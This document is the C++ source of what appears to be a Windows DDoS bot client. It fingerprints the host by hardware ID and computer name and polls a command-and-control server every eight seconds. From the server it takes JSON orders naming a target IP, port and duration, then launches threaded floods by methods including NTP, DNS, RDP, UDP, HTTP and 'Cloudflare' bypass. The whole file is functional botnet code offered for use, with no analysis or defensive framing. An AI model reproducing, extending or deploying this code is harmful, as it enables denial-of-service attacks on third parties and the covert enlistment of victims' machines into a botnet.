#include <iostream>
#include <thread>
#include <vector>
#include <algorithm> 
#include <winsock2.h>
#include <curl/curl.h>
#include <json/json.h>
#include "BLib.h"
#include "Log.h"

#include "NTP.h"
#include "DNS.h"
#include "RDP.h"
#include "TCP.h"
#include "UDP.h"
#include "HTTP.h"
#include "SSH.h"
#include "HTTPBypass.h"
#include "Cloudflare.h"
#define SHOWCONSOLE
template <typename AttackType>
void attackWrapper(std::shared_ptr<AttackType> attackObj, std::vector<std::thread>& threadPool, int threads) {
    for (int i = 0; i < threads; ++i) {
        threadPool.emplace_back(&AttackType::attack, attackObj);
    }
}
void launchAttack(const std::string& method, const std::string& target, int port, int threads, int duration) {
    std::vector<std::thread> threadPool;
    std::string Method = to_lower(method);
    // Use shared_ptr for managing object lifetimes across threads
    if (Method == "ntp") {
        std::shared_ptr<NTP> ntp = std::make_shared<NTP>(target, port, duration);
        attackWrapper(ntp, threadPool, threads);
    }
    else if (Method == "dns") {
        std::shared_ptr<DNS> dns = std::make_shared<DNS>(target, port, duration);
        attackWrapper(dns, threadPool, threads);
    }
    else if (Method == "rdp") {
        std::shared_ptr<RDP> rdp = std::make_shared<RDP>(target, port, duration);
        attackWrapper(rdp, threadPool, threads);
    }
    else if (Method == "tcp") {
        std::shared_ptr<TCP> tcp = std::make_shared<TCP>(target, port, duration);
        attackWrapper(tcp, threadPool, threads);
    }
    else if (Method == "udp") {
        std::shared_ptr<UDP> udp = std::make_shared<UDP>(target, port, duration);
        attackWrapper(udp, threadPool, threads);
    }
    else if (Method == "http") {
        std::shared_ptr<HTTP> http = std::make_shared<HTTP>(target, port, duration);
        attackWrapper(http, threadPool, threads);
    }
    else if (Method == "ssh") {
        std::shared_ptr<SSH> ssh = std::make_shared<SSH>(target, port, duration);
        attackWrapper(ssh, threadPool, threads);
    }
    else if (Method == "httpbypass") {
        std::shared_ptr<HTTPBypass> httpbypass = std::make_shared<HTTPBypass>(target, port, duration);
        attackWrapper(httpbypass, threadPool, threads);
    }
    else if (Method == "cloudflare") {
        std::shared_ptr<Cloudflare> cloudflare = std::make_shared<Cloudflare>(target, port, duration);
        attackWrapper(cloudflare, threadPool, threads);
    }
    else {
        std::cerr << "Invalid method: " << Method << std::endl;
        return;
    }

    std::this_thread::sleep_for(std::chrono::seconds(duration));
    Log::out() << "Request Ended" << Log::LOG_DEBUG;
    for (auto& th : threadPool) {
        if (th.joinable()) {
            th.join();
        }
    }
}
bool parseAndExecuteAttack(const std::string& response, std::deque<std::string>& hashLog) {
    Json::Value jsonData;
    Json::Reader jsonReader;

    if (!jsonReader.parse(response, jsonData) || jsonData.empty()) {
        return false;
    }
    if (jsonData.isMember("method") && jsonData.isMember("ip") && jsonData.isMember("port") &&
        jsonData.isMember("strength") && jsonData.isMember("length") && jsonData.isMember("hash")) {

        std::string method = jsonData["method"].asString();
        std::string target = jsonData["ip"].asString();

        int port;
        try {
            port = std::stoi(jsonData["port"].asString());
        }
        catch (const std::exception&) {
            return false;
        }

        int strength = std::stoi(jsonData["strength"].asString());
        int threads = std::clamp(strength * 4, 8, 512);
        int duration = std::stoi(jsonData["length"].asString());
        std::string hash = jsonData["hash"].asString();

        if (std::find(hashLog.begin(), hashLog.end(), hash) == hashLog.end()) {
            HANDLE hConsole = GetStdHandle(STD_OUTPUT_HANDLE);
#ifdef SHOWCONSOLE

            SetConsoleTextAttribute(hConsole, FOREGROUND_BLUE | FOREGROUND_INTENSITY);
            std::cout << "=================" << std::endl;
            std::cout << "IP: " << target << std::endl;
            std::cout << "Port: " << port << std::endl;
            std::cout << "Threads: " << threads << std::endl;
            std::cout << "Duration: " << duration << std::endl;
            std::cout << "=================" << std::endl;
            SetConsoleTextAttribute(hConsole, FOREGROUND_RED | FOREGROUND_GREEN | FOREGROUND_BLUE);

#endif // SHOWCONSOLE
            std::thread(launchAttack, method, target, port, threads, duration).detach();
            hashLog.push_back(hash);
            if (hashLog.size() > 10) {
                hashLog.pop_front();
            }
        }
        return true;
    }
    return false;
}
void StartBotInstance() {
    Log::out() << "Initilizing Satellite Client..." << Log::LOG_INFO;
    WSADATA wsaData;
    int wsaStartupResult = WSAStartup(MAKEWORD(2, 2), &wsaData);
    if (wsaStartupResult != 0) {
        std::cerr << "WSAStartup failed: " << wsaStartupResult << std::endl;
        return;
    }
    curl_global_init(CURL_GLOBAL_DEFAULT);

    Log::out() << "Requesting Satellite Client Key..." << Log::LOG_DEBUG;
    char computerName[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD computerNameSize = sizeof(computerName) / sizeof(computerName[0]);
    GetComputerNameA(computerName, &computerNameSize);
    std::string hwid = GetHWID() + "." + computerName;
    hwid.erase(std::remove(hwid.begin(), hwid.end(), ' '), hwid.end());
    Json::Value headerjson;
    headerjson["DeviceName"] = "B1:" + hwid;

    Json::StreamWriterBuilder writer;
    std::string requestBody = Json::writeString(writer, headerjson);

    std::deque<std::string> hashLog;
    Log::out() << "Started Satellite Client." << Log::LOG_INFO;

    while (true) {
        std::this_thread::sleep_for(std::chrono::milliseconds(8000));
        try {
            std::string response = performHTTPRequest("https://analytis.magmamc.dev/API/2/InfoNotice", requestBody);
            if (response.empty()) {
                continue;
            }

            parseAndExecuteAttack(response, hashLog);
        }
        catch(...) {

        }
    }

    curl_global_cleanup();
}